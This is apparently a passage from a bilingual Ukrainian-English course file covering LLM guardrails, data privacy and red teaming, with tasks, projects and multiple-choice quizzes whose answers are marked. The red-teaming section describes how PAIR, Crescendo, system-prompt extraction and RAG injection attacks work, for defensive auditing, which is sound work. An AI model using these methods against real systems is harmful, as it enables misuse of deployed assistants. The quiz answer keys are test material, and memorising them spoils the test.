why.en: Most replies are clearly safe, and a small classifier decides them in milliseconds. The expensive check is needed only where the classifier is unsure. Sampling misses 90% of violations, and self-checking within the same generation is vulnerable to the same injection.

#### 3

uk: Output rail перевіряє відповідь після завершення генерації, але UI показує токени через streaming. Що не так і як виправити?
en: An output rail checks the reply after generation finishes, but the UI shows tokens through streaming. What is wrong and how is it fixed?

- [ ] uk: Нічого: відповідь можна прибрати з UI після вердикту, і цього досить
  en: Nothing: the reply can be removed from the UI after the verdict, which is enough
- [ ] uk: Вимкнути streaming для всіх користувачів, бо разом із rail вони несумісні
  en: Turn off streaming for all users, because it is incompatible with any rail
- [ ] uk: Перевіряти лише перші 50 токенів, бо порушення бувають на початку
  en: Check only the first 50 tokens, because violations happen at the start
- [x] uk: Користувач уже побачив текст; треба перевіряти фрагменти до показу
  en: The user has already seen the text; chunks must be checked before display

why.uk: Прибрати текст після показу запізно: його вже прочитали чи скопіювали. Буферизація по реченнях чи фрагментах з перевіркою до показу зберігає більшість переваг streaming ціною невеликої затримки. Порушення можуть зʼявитися будь-де у відповіді.
why.en: Removing text after it was shown is too late: it has already been read or copied. Buffering by sentence or chunk and checking before display keeps most of the benefit of streaming at the cost of a small delay. Violations can appear anywhere in the reply.

#### 4

uk: Input rail має 2% false positive rate, і на мільйоні запитів на день скаржаться звичайні користувачі. Що робити першим?
en: An input rail has a 2% false positive rate, and with a million requests a day ordinary users complain. What should be done first?

- [ ] uk: Вимкнути rail, бо скарги користувачів шкодять продукту більше
  en: Turn the rail off, because user complaints hurt the product more
- [x] uk: Розібрати хибні блокування й налаштувати пороги по категоріях
  en: Analyse the false blocks and tune the per-category thresholds
- [ ] uk: Додати другий rail послідовно, щоб він перевіряв рішення першого
  en: Add a second rail in sequence to double-check the first one's verdicts
- [ ] uk: Підняти загальний поріг для всіх категорій, доки скарги не зникнуть
  en: Raise the overall threshold for all categories until complaints stop

why.uk: Спершу треба зрозуміти, які категорії й типи запитів дають хибні блокування. Тоді пороги налаштовують точково, а для пограничних випадків замість блокування використовують попередження чи уточнення. Загальне підняття порогу сліпо знижує recall усіх категорій.
why.en: First understand which categories and request types produce the false blocks. Thresholds are then tuned precisely, and borderline cases get a warning or a clarification instead of a block. Raising the overall threshold blindly lowers recall in every category.

#### 5

uk: Tool `get_customer(customer_id)` працює через сервісний акаунт з доступом до всіх tenants, а system prompt каже звертатися лише до даних поточного tenant. Як закрити ризик?
en: The `get_customer(customer_id)` tool runs under a service account with access to all tenants, and the system prompt says to touch only the current tenant's data. How do you close the risk?

- [ ] uk: Посилити інструкцію в system prompt і додати few-shot приклади відмов
  en: Strengthen the system prompt rule and add few-shot refusal examples
- [ ] uk: Перевіряти output rail, чи відповідь містить імена з чужих tenants
  en: Have an output rail check the reply for names from other tenants
- [x] uk: Брати tenant із сесії й перевіряти доступ у коді tool
  en: Take the tenant from the session and check access in tool code
- [ ] uk: Приховати `customer_id` від моделі, кодуючи його в base64
  en: Hide `customer_id` from the model by encoding it in base64

why.uk: Prompt і output rails ймовірнісні, а injection чи помилка моделі підставить будь-який `customer_id`. Межа довіри має бути в коді: tenant береться з автентифікованої сесії, запит до бази фільтрується за ним, а сервісний акаунт отримує мінімальні права.
why.en: Prompts and output rails are probabilistic, and an injection or a model error will pass any `customer_id`. The trust boundary must be in code: the tenant comes from the authenticated session, the database query filters by it, and the service account gets least privilege.

## Skill: llm-data-privacy

uk: Приватність даних в LLM-системах
en: Data privacy in LLM systems
requires: llm-apis, sql-postgres

### Description

uk: Виявлення та псевдонімізація PII (Presidio, власні recognizers), мінімізація даних у prompts, інвентаризація місць, куди потрапляють prompts і відповіді: логи, траси, vector store, кеші, eval-набори, сховища провайдера. Політики провайдерів (навчання на даних, abuse monitoring, Zero Data Retention), data residency, retention і право на видалення за GDPR, ризик запамʼятовування даних моделлю при fine-tuning.
en: Detecting and pseudonymising PII (Presidio, custom recognizers), data minimisation in prompts, and an inventory of where prompts and responses end up: logs, traces, vector stores, caches, eval sets, provider-side storage. Provider policies (training on data, abuse monitoring, Zero Data Retention), data residency, retention and the right to erasure under GDPR, and the risk of a model memorising data during fine-tuning.

### Sources

- [Microsoft Presidio](https://microsoft.github.io/presidio/)
- [OpenAI: Data controls in the OpenAI platform](https://developers.openai.com/api/docs/guides/your-data)
- [Anthropic: API and data retention](https://platform.claude.com/docs/en/manage-claude/api-and-data-retention)
- [Microsoft: Data, privacy, and security for Foundry Models](https://learn.microsoft.com/en-us/azure/foundry/responsible-ai/openai/data-privacy)
- [EUR-Lex: General Data Protection Regulation (GDPR)](https://eur-lex.europa.eu/eli/reg/2016/679/oj)
- [OWASP: LLM02 Sensitive Information Disclosure](https://genai.owasp.org/llmrisk/llm022025-sensitive-information-disclosure/)

### Tasks

- uk: Знайти й замаскувати PII у 50 зверненнях підтримки через Presidio Analyzer і Anonymizer, додати власний recognizer для внутрішнього ID клієнта і порахувати recall відносно ручної розмітки окремо для імен, email, телефонів та IBAN.
  en: Find and mask PII in 50 support tickets with Presidio Analyzer and Anonymizer, add a custom recognizer for the internal customer ID, and compute recall against manual labels separately for names, emails, phone numbers and IBANs.
- uk: Реалізувати оборотну псевдонімізацію перед викликом LLM: PII замінюється на типізовані плейсхолдери (`<PERSON_1>`, `<EMAIL_1>`), мапа живе лише в межах запиту, а у відповіді значення відновлюються. Тест перевіряє, що в тілі запиту до провайдера немає жодного оригінального значення.
  en: Implement reversible pseudonymisation before the LLM call: PII is replaced with typed placeholders (`<PERSON_1>`, `<EMAIL_1>`), the mapping lives only within the request, and the values are restored in the response. A test checks that the request body sent to the provider contains none of the original values.
- uk: Скласти інвентар даних LLM-фічі: кожне місце, де зберігаються prompts чи відповіді (логи застосунку, траси, сховища провайдера, vector store, кеш, eval-набори, бекапи), з власником, строком зберігання і способом видалення.
  en: Build a data inventory for an LLM feature: every place where prompts or responses are stored (application logs, traces, provider-side storage, vector store, cache, eval sets, backups), with an owner, a retention period and a deletion method.
- uk: Реалізувати retention у PostgreSQL: вміст розмов старших за N днів видаляється щоденним job, а метадані (токени, вартість, версія prompt) лишаються. Перевірити на таблиці, партиціонованій за місяцями, що старі партиції видаляються через `DROP`, а не масовий `DELETE`.
  en: Implement retention in PostgreSQL: conversation content older than N days is removed by a daily job, while metadata (tokens, cost, prompt version) stays. On a table partitioned by month, check that old partitions are removed with `DROP` rather than a mass `DELETE`.
- uk: Реалізувати право на видалення для користувача по всіх сховищах: рядки в PostgreSQL, embeddings у pgvector, кеш відповідей, eval-набори і обʼєкти, збережені в провайдера через API (файли, збережені responses). Тест після видалення шукає дані користувача в кожному з них.
  en: Implement the right to erasure for a user across all stores: rows in PostgreSQL, embeddings in pgvector, the response cache, eval sets, and objects stored with the provider through the API (files, stored responses). After deletion, a test searches for the user's data in each of them.
- uk: Порівняти налаштування даних двох провайдерів для свого сценарію (використання для навчання, строк abuse monitoring, умови Zero Data Retention, функції, що зберігають стан, регіони data residency) і записати рішення як decision record.
  en: Compare the data controls of two providers for your scenario (use for training, abuse-monitoring retention, Zero Data Retention terms, features that store state, data residency regions) and write the decision down as a decision record.

### Project

uk: PII-безпечний шлюз для LLM-обробки звернень підтримки: (1) PII виявляється й псевдонімізується до будь-якого виклику провайдера з recall не нижче 95% на розміченому наборі з 200 звернень, включно з внутрішніми ID; (2) автоматичний тест сканує логи й траси прогону і не знаходить жодного оригінального значення PII; (3) retention виконується щоденним job, а строк зберігання вмісту задано конфігом і покрито тестами; (4) endpoint видалення прибирає дані користувача з PostgreSQL, vector index, кешу й сховищ провайдера та пише запис в audit log без самих даних.
en: A PII-safe gateway for LLM processing of support tickets: (1) PII is detected and pseudonymised before any provider call, with recall of at least 95% on a labelled set of 200 tickets, internal IDs included; (2) an automated test scans the run's logs and traces and finds no original PII value; (3) retention runs as a daily job, the content retention period is set by config and covered by tests; (4) an erasure endpoint removes a user's data from PostgreSQL, the vector index, the cache and provider-side storage, and writes an audit log entry without the data itself.

### Quiz: basic

#### 1

uk: Ви замінили імена клієнтів на `<PERSON_1>` і зберігаєте мапу для відновлення. Чи лишаються ці дані персональними за GDPR?
en: You replaced customer names with `<PERSON_1>` and keep a mapping to restore them. Are these data still personal data under GDPR?

- [ ] uk: Ні, бо в тексті більше немає імен
  en: No, because the text no longer contains names
- [ ] uk: Ні, якщо мапа зберігається в окремій захищеній базі
  en: No, if the mapping sits in a separate secure database
- [ ] uk: Так, але лише поки мапа зашифрована
  en: Yes, but only while the mapping is encrypted
- [x] uk: Так, бо за допомогою мапи їх можна повʼязати з людиною
  en: Yes, because the mapping can link them back to a person

why.uk: Псевдонімізовані дані, які можна повʼязати з людиною за допомогою додаткової інформації, за GDPR лишаються персональними. Псевдонімізація знижує ризик, але не виводить дані з-під регулювання; це робить лише справжня анонімізація.
why.en: Pseudonymised data that can be linked to a person using additional information remain personal data under GDPR. Pseudonymisation lowers risk but does not take data out of scope; only true anonymisation does.

#### 2

uk: Що з цього правда для даних, надісланих в OpenAI API за замовчуванням?
en: Which of these is true by default for data sent to the OpenAI API?

- [ ] uk: Використовуються для навчання моделей, якщо не вимкнути це в налаштуваннях
  en: They are used to train models unless you turn it off in the settings
- [x] uk: Не використовуються для навчання, але abuse monitoring логи живуть до 30 днів
  en: Not used for training, but abuse-monitoring logs are kept for up to 30 days
- [ ] uk: Не зберігаються взагалі, бо всі endpoints за замовчуванням працюють як Zero Data Retention
  en: Not stored at all, because every endpoint works as Zero Data Retention by default
- [ ] uk: Зберігаються безстроково, доки організація не видалить свій акаунт
  en: Stored indefinitely until the organisation deletes its account

why.uk: Дані API за замовчуванням не йдуть у навчання без явної згоди, але abuse monitoring логи зберігаються до 30 днів, якщо закон не вимагає довше. Zero Data Retention — окремий контроль, що потребує схвалення, і не всі функції з ним сумісні.
why.en: API data are not used for training by default without an explicit opt-in, but abuse-monitoring logs are kept for up to 30 days unless the law requires longer. Zero Data Retention is a separate control that requires approval, and not every feature is compatible with it.

#### 3

uk: Тексти звернень з PII ви зберігаєте в pgvector як embeddings. Як ставитися до самих векторів?
en: You store ticket texts containing PII in pgvector as embeddings. How should the vectors themselves be treated?

- [ ] uk: Як анонімні дані, бо з вектора в принципі неможливо відновити текст
  en: As anonymous data, because text can never be recovered from a vector at all
- [ ] uk: Як технічні дані, які не підпадають під запити на видалення від користувачів
  en: As technical data that is not subject to users' erasure requests under GDPR
- [x] uk: Як похідні персональні дані: захищати й видаляти разом з джерелом
  en: As derived personal data: protect them and delete them with the source
- [ ] uk: Як публічні дані, бо модель embeddings належить провайдеру
  en: As public data, because the embedding model belongs to the provider

why.uk: Існують атаки inversion, які частково відновлюють текст з embeddings, а поруч із векторами зазвичай лежать сам чанк і metadata. Тож vector store входить в інвентар персональних даних і в процес видалення.
why.en: Inversion attacks exist that partially recover text from embeddings, and the chunk itself and its metadata usually sit next to the vectors. So the vector store belongs in the personal data inventory and in the erasure process.

#### 4

uk: Чим data residency відрізняється від Zero Data Retention?
en: How does data residency differ from Zero Data Retention?

- [x] uk: Residency — де дані зберігаються й обробляються, ZDR — чи зберігаються взагалі
  en: Residency is where data are stored and processed, ZDR is whether they are kept
- [ ] uk: Residency стосується лише бекапів, а ZDR — лише логів застосунку
  en: Residency applies only to backups, and ZDR only to application logs
- [ ] uk: Це одне й те саме, просто різні провайдери називають цю гарантію по-різному
  en: They are the same; different providers just call this guarantee differently
- [ ] uk: Residency вмикає шифрування даних, а ZDR вмикає їх анонімізацію
  en: Residency turns on data encryption, while ZDR turns on anonymisation

why.uk: Це незалежні вимоги: клієнту може бути потрібно, щоб дані не покидали ЄС, навіть якщо провайдер їх зберігає, або щоб вони взагалі не зберігалися незалежно від регіону. Часто потрібні обидві.
why.en: They are independent requirements: a customer may need data to stay in the EU even if the provider stores them, or need them not to be stored at all regardless of region. Often both are needed.

#### 5

uk: Для підсумку звернення LLM отримує повний запис CRM: імʼя, дату народження, адресу, історію платежів і текст звернення. Що порушено?
en: To summarise a ticket, the LLM receives the full CRM record: name, date of birth, address, payment history and the ticket text. What is violated?

- [ ] uk: Нічого, якщо провайдер має звіт SOC 2 і з ним підписано окремий DPA
  en: Nothing, as long as the provider has a SOC 2 report and a signed DPA
- [ ] uk: Ліміт context window, бо запис CRM завеликий
  en: The context window limit, because the CRM record is too big
- [ ] uk: Правило, що PII можна передавати лише через `system` prompt
  en: The rule that PII may only be passed through the `system` prompt
- [x] uk: Мінімізація даних: передавати слід лише поля, потрібні для задачі
  en: Data minimisation: only the fields the task needs should be sent

why.uk: Принцип мінімізації вимагає обробляти лише дані, потрібні для мети. Дата народження й адреса не допомагають підсумку, але збільшують обсяг, який може витекти через логи, траси чи відповідь моделі.
why.en: The minimisation principle requires processing only the data needed for the purpose. Date of birth and address do not help the summary but enlarge what can leak through logs, traces or the model's reply.

#### 6

uk: Presidio з налаштуваннями за замовчуванням погано знаходить імена в українських зверненнях. Яка найімовірніша причина?
en: Presidio with default settings finds names in Ukrainian tickets poorly. What is the most likely reason?

- [ ] uk: Presidio шукає PII лише регулярними виразами, без жодних моделей
  en: Presidio searches for PII with regular expressions only, no models
- [x] uk: Типова NLP-модель для NER налаштована на англійську мову
  en: The default NLP model for NER is set up for English
- [ ] uk: Presidio не підтримує текст у кодуванні UTF-8
  en: Presidio does not support text in UTF-8 encoding
- [ ] uk: Імена в принципі не належать до PII в Presidio
  en: Names are not considered PII in Presidio at all

why.uk: Імена Presidio знаходить через NER-модель (за замовчуванням англійську spaCy), а regex-recognizers покривають шаблонні сутності на кшталт email чи IBAN. Для іншої мови потрібно налаштувати відповідну NLP-модель і перевірити recall на своїх даних.
why.en: Presidio finds names through an NER model (an English spaCy model by default), while regex recognizers cover patterned entities such as emails or IBANs. Another language needs a matching NLP model configured, and recall checked on your own data.

### Quiz: advanced

#### 1

uk: Організація отримала схвалення Zero Data Retention, але сервіс використовує збережені responses і vector stores провайдера для file search. Що треба перевірити?
en: The organisation was approved for Zero Data Retention, but the service uses the provider's stored responses and vector stores for file search. What needs checking?

- [x] uk: Чи ці функції ZDR-eligible: stateful-функції можуть зберігати дані
  en: Whether these features are ZDR-eligible: stateful ones may still keep data
- [ ] uk: Нічого: після схвалення ZDR провайдер не зберігає жодних даних організації
  en: Nothing: once ZDR is approved, the provider stores no data of the organisation
- [ ] uk: Лише те, чи вимкнено використання даних для навчання моделей провайдера
  en: Only whether the use of data for training the provider's models is turned off
- [ ] uk: Чи сервіс розгорнуто в тому самому регіоні, що й vector stores провайдера
  en: Whether the service is deployed in the same region as the provider's vector stores

why.uk: ZDR прибирає вміст з abuse monitoring логів, але функції, яким за природою потрібне зберігання (файли, vector stores, збережений стан розмови), можуть зберігати дані й надалі. Сумісність перевіряють за таблицею eligibility для кожного endpoint.
why.en: ZDR removes content from abuse-monitoring logs, but features that inherently need storage (files, vector stores, stored conversation state) may still keep data. Compatibility is checked against the eligibility table for each endpoint.

#### 2

uk: Після заміни всіх імен на `[REDACTED]` підсумки розмов плутають, хто що сказав. Як виправити, не відмовляючись від маскування?
en: After replacing every name with `[REDACTED]`, conversation summaries confuse who said what. How do you fix it without giving up masking?

- [ ] uk: Повернути справжні імена лише для довгих розмов
  en: Restore the real names only for long conversations
- [ ] uk: Видаляти імена повністю, без жодного плейсхолдера на їхньому місці
  en: Remove the names entirely, leaving no placeholder in their place
- [x] uk: Стабільні типізовані плейсхолдери для кожної сутності
  en: Stable typed placeholders for each entity
- [ ] uk: Замінювати імена випадковими новими для кожного повідомлення
  en: Replace names with new random ones for every message

why.uk: Один плейсхолдер для всіх стирає різницю між людьми. Стабільні `<PERSON_1>`, `<PERSON_2>` у межах розмови зберігають структуру, а відновлення після відповіді повертає зміст. Вплив на якість варто виміряти на eval-наборі.
why.en: A single placeholder for everyone erases the difference between people. Stable `<PERSON_1>`, `<PERSON_2>` within a conversation keep the structure, and restoring after the reply brings the meaning back. The quality impact should be measured on an eval set.

#### 3

uk: Команда хоче зробити fine-tuning на реальних розмовах з клієнтами. Який ризик приватності тут специфічний?
en: A team wants to fine-tune on real customer conversations. Which privacy risk is specific here?

- [ ] uk: Fine-tuning видаляє з моделі всі персональні дані, вивчені під час pretraining
  en: Fine-tuning removes all previously learned personal data from the model
- [x] uk: Модель може запамʼятати рідкісні рядки й видати їх іншим користувачам
  en: The model may memorise rare strings and reveal them to other users
- [ ] uk: Fine-tuned модель автоматично отримує доступ до бази даних клієнтів
  en: A fine-tuned model automatically gets access to the customer database
- [ ] uk: Провайдер публікує датасети fine-tuning у відкритому доступі
  en: The provider publishes fine-tuning datasets publicly

why.uk: Моделі здатні дослівно відтворювати рідкісні послідовності з навчальних даних, і такі витоки вдається витягти цілеспрямованими запитами. Запит на видалення для ваг означає перенавчання, тому дані деідентифікують і чистять до навчання.
why.en: Models can reproduce rare sequences from their training data verbatim, and such leaks can be extracted with targeted queries. An erasure request against weights means retraining, so data are de-identified and cleaned before training.

#### 4

uk: Клієнт з ЄС вимагає, щоб дані не покидали ЄС. Команда перемкнула LLM-провайдера на європейський регіон. Що ще варто перевірити?
en: An EU customer requires that data do not leave the EU. The team switched the LLM provider to a European region. What else should be checked?

- [ ] uk: Нічого: регіон провайдера LLM повністю визначає, де живуть усі дані
  en: Nothing: the LLM provider's region decides where all data live
- [ ] uk: Лише те, щоб сервери застосунку стояли в тому самому датацентрі
  en: Only that the application servers sit in the same data centre
- [ ] uk: Чи модель у європейському регіоні не гірша за якістю
  en: Whether the model in the European region is not worse in quality
- [x] uk: Кожен хоп даних: tracing і логи, eval-інструменти, бекапи, субпроцесори
  en: Every data hop: tracing and logs, eval tools, backups, subprocessors

why.uk: Prompts і відповіді часто копіюються в SaaS для observability, eval-платформи, системи підтримки й бекапи. Вимога residency стосується всіх цих місць, тому її перевіряють по інвентарю даних, а не лише за налаштуванням LLM-endpoint.
why.en: Prompts and replies are often copied into observability SaaS, eval platforms, support systems and backups. A residency requirement applies to all of these, so it is checked against the data inventory, not only the LLM endpoint setting.

## Skill: red-teaming

uk: Red teaming LLM-систем
en: Red teaming LLM systems
requires: prompt-injection, eval-design

### Description

uk: Моделювання загроз для LLM-застосунків за OWASP Top 10 for LLM Applications і MITRE ATLAS, ручні та автоматизовані атаки: jailbreaks, injection, витяг `system` prompt, витік даних, зловживання tools. Інструменти garak, PyRIT і promptfoo red teaming, автоматичні атакувальники PAIR і Crescendo, attack success rate, адаптивні атаки проти захистів. Перетворення знахідок на регресійний набір і повторну перевірку після виправлень. Security audit агента за категоріями: витяг system prompt, доступ до даних іншого tenant, injection через документ у RAG, неавторизовані дії, некоректні аргументи tools і нескінченні цикли (unbounded consumption).
en: Threat modelling LLM applications with the OWASP Top 10 for LLM Applications and MITRE ATLAS, manual and automated attacks: jailbreaks, injection, `system` prompt extraction, data leaks, tool abuse. The garak, PyRIT and promptfoo red-teaming tools, the PAIR and Crescendo automated attackers, attack success rate, and adaptive attacks against defences. Turning findings into a regression suite and retesting after fixes. A security audit of an agent by category: system prompt extraction, access to another tenant's data, injection through a RAG document, unauthorised actions, malformed tool arguments and infinite loops (unbounded consumption).

### Sources

- [NVIDIA garak](https://github.com/NVIDIA/garak)
- [Microsoft PyRIT](https://github.com/microsoft/PyRIT)
- [promptfoo: LLM red teaming](https://www.promptfoo.dev/docs/red-team/)
- [Chao et al.: Jailbreaking Black Box LLMs in Twenty Queries (PAIR)](https://arxiv.org/abs/2310.08419)
- [Russinovich et al.: The Crescendo Multi-Turn LLM Jailbreak Attack](https://arxiv.org/abs/2404.01833)
- [Debenedetti et al.: AgentDojo](https://arxiv.org/abs/2406.13352)
- [OWASP Top 10 for LLM Applications](https://genai.owasp.org/llm-top-10/)
- [MITRE ATLAS](https://atlas.mitre.org/)
- [OWASP: LLM07 System Prompt Leakage](https://genai.owasp.org/llmrisk/llm072025-system-prompt-leakage/)

### Tasks

- uk: Написати threat model для свого LLM-застосунку: активи, атакувальники, точки входу (користувач, документи, результати tools), межі довіри. Звʼязати 10+ сценаріїв з категоріями OWASP Top 10 for LLM і техніками MITRE ATLAS та впорядкувати їх за ймовірністю й шкодою.
  en: Write a threat model for your LLM application: assets, attackers, entry points (user, documents, tool results), trust boundaries. Map 10+ scenarios to OWASP Top 10 for LLM categories and MITRE ATLAS techniques, and rank them by likelihood and impact.
- uk: Запустити garak проти свого endpoint або локальної моделі з probes `promptinject`, `latentinjection`, `encoding` і `dan`, розібрати звіт: які detectors спрацювали і який ASR у кожного probe.
  en: Run garak against your endpoint or a local model with the `promptinject`, `latentinjection`, `encoding` and `dan` probes, and analyse the report: which detectors fired and what the ASR of each probe is.
- uk: Налаштувати promptfoo red teaming проти HTTP-endpoint свого застосунку: опис призначення, plugins для витоку PII, витягу `system` prompt і надмірних прав, strategies на кшталт base64 і multi-turn. Розібрати знахідки й відсіяти хибні спрацювання.
  en: Set up promptfoo red teaming against your application's HTTP endpoint: a purpose description, plugins for PII leaks, `system` prompt extraction and excessive agency, and strategies such as base64 and multi-turn. Triage the findings and weed out false positives.
- uk: Написати власного атакувальника в стилі PAIR: LLM-атакувальник до 20 разів переписує запит на основі відповіді цілі й оцінки judge, а ціль — порушити бізнес-правило (наприклад, пообіцяти повернення коштів). Порівняти ASR зі статичними payloads.
  en: Write your own PAIR-style attacker: an attacker LLM rewrites the request up to 20 times based on the target's reply and a judge's score, and the goal is to break a business rule (for example, promise a refund). Compare its ASR with static payloads.
- uk: Провести multi-turn атаку Crescendo через PyRIT проти свого чат-бота, порівняти ASR з однокроковими атаками на ту саму ціль і додати перевірку, що оцінює всю розмову, а не лише останню репліку.
  en: Run a multi-turn Crescendo attack through PyRIT against your chatbot, compare its ASR with single-turn attacks on the same goal, and add a check that judges the whole conversation rather than only the last turn.
- uk: Перетворити підтверджені знахідки на регресійний набір: кожна знахідка стає кейсом з очікуваною безпечною поведінкою і мутаціями (перефразування, переклад, кодування). Запускати його в CI і відстежувати ASR між релізами.
  en: Turn confirmed findings into a regression suite: each finding becomes a case with the expected safe behaviour and mutations (paraphrase, translation, encoding). Run it in CI and track ASR across releases.
- uk: Написати 30+ автоматизованих security test cases для агента підтримки в шести категоріях (витяг system prompt, дані іншого tenant, injection через документ у RAG, неавторизована дія, некоректні аргументи tools, спроба нескінченного циклу), кожен з очікуваною безпечною поведінкою, і запускати їх як pytest.
  en: Write 30+ automated security test cases for a support agent in six categories (system prompt extraction, another tenant's data, injection through a RAG document, an unauthorised action, malformed tool arguments, an attempt at an infinite loop), each with the expected safe behaviour, and run them with pytest.

### Project

uk: Security audit Customer Support Agent (або іншого вашого агента з RAG і tools): (1) threat model з 10+ сценаріями, привʼязаними до OWASP Top 10 for LLM, з пріоритетами; (2) щонайменше 30 security test cases у шести категоріях — спроби отримати system prompt, дані іншого tenant, prompt injection через документ у RAG, неавторизована дія, некоректні аргументи tools і нескінченний цикл, — плюс автоматичні скани (garak, PyRIT або promptfoo) з результатами як ASR за категоріями та оцінкою severity; (3) захист реалізовано й перевірено повторним прогоном тих самих атак і їхніх мутацій: критичні операції мають серверну авторизацію, tenant isolation забезпечена на рівні даних, ліміти витрат і кількості кроків застосовуються в коді, секрети не потрапляють у відповіді; (4) результати задокументовано у звіті з ASR до й після, а знахідки оформлено як regression suite, що запускається в CI і валить збірку, коли ASR зростає.
en: A security audit of the Customer Support Agent (or another agent of yours with RAG and tools): (1) a threat model with 10+ scenarios mapped to the OWASP Top 10 for LLM, with priorities; (2) at least 30 security test cases in six categories (attempts to get the system prompt, another tenant's data, prompt injection through a RAG document, an unauthorised action, malformed tool arguments and an infinite loop), plus automated scans (garak, PyRIT or promptfoo) with results as ASR by category and a severity rating; (3) defences are implemented and verified by rerunning the same attacks and their mutations: critical operations have server-side authorization, tenant isolation is enforced at the data level, spend and step limits are enforced in code, and secrets never reach responses; (4) the results are documented in a report with ASR before and after, and the findings are packaged as a regression suite that runs in CI and fails the build when ASR rises.

### Quiz: basic

#### 1

uk: Що вимірює attack success rate (ASR)?
en: What does attack success rate (ASR) measure?

- [x] uk: Частку спроб атаки, в яких атакувальник досяг своєї мети
  en: The share of attack attempts in which the attacker reached their goal
- [ ] uk: Частку запитів, які guardrail за день блокував як атаки
  en: The share of requests the guardrail blocked in a day as attacks
- [ ] uk: Середню кількість токенів, потрібних для успішної атаки
  en: The average number of tokens a successful attack needs
- [ ] uk: Частку вразливостей, які виправили після звіту
  en: The share of vulnerabilities fixed after the report

why.uk: ASR — частка спроб, які за оцінкою detector чи judge досягли мети атаки. Порівнювати ASR має сенс лише за однакового набору атак, кількості спроб і критерію успіху.
why.en: ASR is the share of attempts that reached the attack's goal as judged by a detector or judge. Comparing ASR only makes sense with the same attack set, number of attempts and success criterion.

#### 2

uk: Яку роль у garak виконує detector?
en: What role does a detector play in garak?

- [ ] uk: Генерує атакувальні prompts для цільової моделі
  en: It generates attack prompts for the target model
- [ ] uk: Підключається до API цільової моделі й надсилає їй підготовлені запити
  en: It connects to the target model's API and sends it the prepared requests
- [x] uk: Аналізує відповіді цілі й вирішує, чи вдалася атака
  en: It analyses the target's replies and decides whether the attack worked
- [ ] uk: Збирає звіт у HTML після завершення сканування
  en: It builds the HTML report after the scan finishes

why.uk: У garak probes створюють атаки, generators надсилають їх цілі, а detectors оцінюють відповіді на ознаки успіху атаки. Звіт потім агрегує результати detectors по кожному probe.
why.en: In garak, probes create the attacks, generators send them to the target, and detectors check the replies for signs that an attack succeeded. The report then aggregates the detector results per probe.

#### 3

uk: Як працює PAIR?
en: How does PAIR work?

- [ ] uk: Перебирає градієнтами суфікси до prompt на відкритій моделі
  en: It searches prompt suffixes with gradients on an open model
- [ ] uk: Бере jailbreaks з публічних збірок і надсилає їх по черзі
  en: It takes jailbreaks from public collections and sends them in turn
- [ ] uk: Донавчає цільову модель на шкідливих прикладах
  en: It fine-tunes the target model on harmful examples
- [x] uk: LLM-атакувальник переписує запит за відповідями цілі
  en: An attacker LLM rewrites the request using the target's replies

why.uk: PAIR — black-box атака: модель-атакувальник отримує ціль, відповідь цілі й оцінку judge і переписує запит, часто досягаючи успіху менш ніж за двадцять запитів. Доступ до ваг не потрібен, на відміну від градієнтних атак.
why.en: PAIR is a black-box attack: an attacker model gets the goal, the target's reply and a judge's score, and rewrites the request, often succeeding in fewer than twenty queries. Unlike gradient attacks, it needs no access to the weights.

#### 4

uk: Чим особлива атака Crescendo?
en: What is distinctive about the Crescendo attack?

- [ ] uk: Вона ховає шкідливий запит у base64 всередині одного довгого повідомлення
  en: It hides a harmful request in base64 inside a single long message
- [x] uk: Вона поступово загострює розмову через попередні відповіді моделі
  en: It escalates step by step, building on the model's own replies
- [ ] uk: Вона використовує зображення, щоб обійти текстові фільтри
  en: It uses images to get around text filters
- [ ] uk: Вона заповнює контекст сотнями фальшивих діалогів, де модель погоджується
  en: It fills the context with hundreds of fake dialogues where the model complies

why.uk: Crescendo починає з безневинних питань і крок за кроком підводить модель до забороненого результату, посилаючись на її ж відповіді. Кожна окрема репліка виглядає нешкідливою, тому перевірки окремих повідомлень її пропускають.
why.en: Crescendo starts with innocent questions and step by step leads the model to the forbidden result, referring to its own answers. Each single turn looks harmless, so checks on individual messages miss it.

#### 5

uk: Чому red teaming роблять для всього застосунку, а не лише для базової моделі?
en: Why is red teaming done on the whole application rather than only the base model?

- [ ] uk: Бо базові моделі провайдерів заборонено тестувати умовами використання
  en: Because providers' terms of use forbid testing base models
- [ ] uk: Бо базова модель завжди безпечніша, ніж застосунок на її основі
  en: Because the base model is always safer than an application built on it
- [x] uk: Бо головні ризики — у tools, даних і RAG застосунку
  en: Because the main risks lie in the app's tools, data and RAG
- [ ] uk: Бо результати для базової моделі не відтворюються між запусками
  en: Because results on the base model are not reproducible between runs

why.uk: Витік даних клієнтів, зловживання tool чи injection через документи існують лише в контексті конкретного застосунку. Безпека базової моделі важлива, але не говорить нічого про права, дані й інтеграції вашої системи.
why.en: Customer data leaks, tool abuse or injection through documents exist only in the context of a specific application. Base model safety matters, but says nothing about your system's permissions, data and integrations.

#### 6

uk: Чим red-team набір відрізняється від golden set для eval?
en: How does a red-team set differ from an eval golden set?

- [x] uk: Він складається з ворожих входів і шукає найгірші збої
  en: It is made of adversarial inputs aimed at worst-case failures
- [ ] uk: Він завжди більший, бо містить усі можливі формулювання атак
  en: It is always larger, because it contains every possible wording of an attack
- [ ] uk: Він не потребує критерію успіху, бо результат оцінює людина
  en: It needs no success criterion, because a person judges the result
- [ ] uk: Він складається з реальних запитів користувачів за останній місяць
  en: It consists of real user requests from the last month

why.uk: Golden set відображає типовий розподіл запитів і вимірює якість. Red-team набір навмисно цілиться в порушення політик і дій, щоб знайти слабкі місця, тому середній результат на ньому мало що каже про звичайний трафік.
why.en: A golden set reflects the typical distribution of requests and measures quality. A red-team set deliberately targets policy and action violations to find weak spots, so an average score on it says little about ordinary traffic.

#### 7

uk: Що OWASP радить щодо ризику витоку system prompt (LLM07)?
en: What does OWASP advise about the risk of system prompt leakage (LLM07)?

- [ ] uk: Шифрувати system prompt перед відправкою моделі
  en: Encrypt the system prompt before sending it to the model
- [ ] uk: Додати в prompt інструкцію ніколи не розкривати себе
  en: Add an instruction to the prompt never to reveal itself
- [x] uk: Не тримати в ньому секретів і правил доступу, бо він витече
  en: Keep no secrets or access rules in it, assume it will leak
- [ ] uk: Робити system prompt якомога коротшим, щоб його важче було витягти
  en: Make the system prompt as short as possible so it is harder to extract

why.uk: Текст prompt рано чи пізно витягнуть, тож проблема не в розкритті інструкцій, а в тому, що в них лежить: ключі, внутрішні правила доступу, дані. Авторизація й секрети мають жити поза моделлю, а заборона в prompt лише ускладнює атаку.
why.en: The prompt text will be extracted sooner or later, so the problem is not revealing the instructions but what they contain: keys, internal access rules, data. Authorization and secrets must live outside the model, and a ban in the prompt only makes the attack harder.

#### 8

